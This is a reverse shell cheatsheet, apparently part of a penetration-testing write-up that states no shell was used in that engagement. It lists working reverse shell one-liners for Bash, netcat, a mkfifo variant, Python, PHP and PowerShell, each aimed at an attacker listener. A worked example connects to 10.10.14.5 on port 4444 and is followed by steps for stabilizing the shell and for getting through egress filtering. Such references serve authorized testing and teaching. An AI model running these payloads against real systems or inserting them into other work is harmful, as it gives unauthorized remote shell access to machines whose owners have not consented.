# Reverse Shells Cheatsheet

> [!NOTE]
> No reverse shell was used in this engagement — access was obtained purely through the web application (credential disclosure + IDOR), not code execution. This is a general reference sheet for future use.

## Overview

A reverse shell is a shell session initiated **from the target back to an attacker-controlled listener**, commonly used after achieving remote code execution to obtain interactive command access.

## Common Syntax

```bash
# Attacker (listener)
nc -lvnp <port>

# Target (connects back)
<reverse-shell-payload> <attacker-ip> <port>
```

## Useful Commands

| Payload Type | Example |
|---|---|
| Bash | `bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1` |
| Netcat (with `-e`) | `nc -e /bin/sh ATTACKER_IP PORT` |
| Netcat (no `-e`, mkfifo) | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc ATTACKER_IP PORT >/tmp/f` |
| Python | `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",PORT));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/sh")'` |
| PHP | `php -r '$sock=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'` |
| PowerShell | `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",PORT);...` |

## Important Options

| Component | Description |
|---|---|
| `ATTACKER_IP` | The attacker-controlled machine's IP, running the listener |
| `PORT` | The port the listener is bound to (must match the listener) |
| `-lvnp` | Netcat listener flags: listen, verbose, no DNS, port |

## Examples

```bash
# 1. Start a listener on the attacker machine
nc -lvnp 4444

# 2. Trigger the payload on the target (via RCE, command injection, etc.)
bash -i >& /dev/tcp/10.10.14.5/4444 0>&1

# 3. Stabilize the shell once received
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z, then on attacker:
stty raw -echo; fg
```

## Common Mistakes

- Forgetting the listener must be started **before** triggering the payload.
- Using a payload that isn't available on the target (e.g., no `python3` installed).
- Not stabilizing/upgrading the shell (no job control, no tab completion, easy to lose on `Ctrl+C`).
- Firewalls/egress filtering blocking the callback port — consider testing common outbound-allowed ports (80, 443).

## References

- [PayloadsAllTheThings — Reverse Shell Cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [revshells.com](https://www.revshells.com/) — interactive payload generator

## Key Takeaways

- A reverse shell requires code execution first — it is a post-exploitation technique, not an initial access vector by itself.
- Always match payload syntax to the target's actual available interpreters/binaries.
- Stabilize shells after catching them (`pty.spawn`, `stty raw -echo`) for a usable interactive session.
